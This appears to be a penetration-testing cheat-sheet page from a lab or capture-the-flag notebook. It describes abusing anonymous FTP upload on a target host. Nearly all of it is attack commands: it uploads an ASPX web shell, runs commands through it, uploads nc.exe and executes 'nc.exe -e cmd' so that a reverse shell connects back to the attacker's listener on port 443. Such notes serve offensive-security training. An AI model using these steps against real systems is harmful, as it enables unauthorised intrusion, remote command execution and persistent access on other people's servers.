---
icon: folder-open
description: FTP file upload abuse with an ASPX web shell and nc.exe reverse shell.
layout:
  description:
    visible: false
---

# FTP - Reverse Shell and Web Shell Attack

## **Reverse Shell via FTP Upload**

### **Upload an ASPX web shell**

Use an existing web shell, **`cmd.aspx`**, from SecLists:

```bash
locate cmd.aspx
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Upload it to the FTP server:

```bash
ftp 10.10.10.5
anonymous
put aspx_cmd.aspx
```

Access the web shell through the HTTP server and execute commands, for example:

```bash
ipconfig
```

<figure><img src="../../.gitbook/assets/image (2516).png" alt=""><figcaption></figcaption></figure>

### **Upload the `nc.exe` binary for a reverse shell**

Download **`nc.exe`** from SecLists:

```bash
locate nc.exe 
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Upload it to the FTP server:

```bash
ftp 10.10.10.5
anonymous
put nc.exe
```

From the web shell, locate **`nc.exe`** on the target server:

```powershell
dir /s C:/nc.exe
```

### **Set up the reverse shell**

<figure><img src="../../.gitbook/assets/image (2517).png" alt=""><figcaption></figcaption></figure>

**Listen on port 443:**

Set up an `nc` listener on port 443:

```bash
rlwrap nc -nvlp 443
```

From the target machine, execute the following command through the web shell:

```powershell
C:/inetpub/wwwroot/nc.exe -e cmd 10.10.14.26 443
```

<figure><img src="../../.gitbook/assets/image (2518).png" alt=""><figcaption></figcaption></figure>
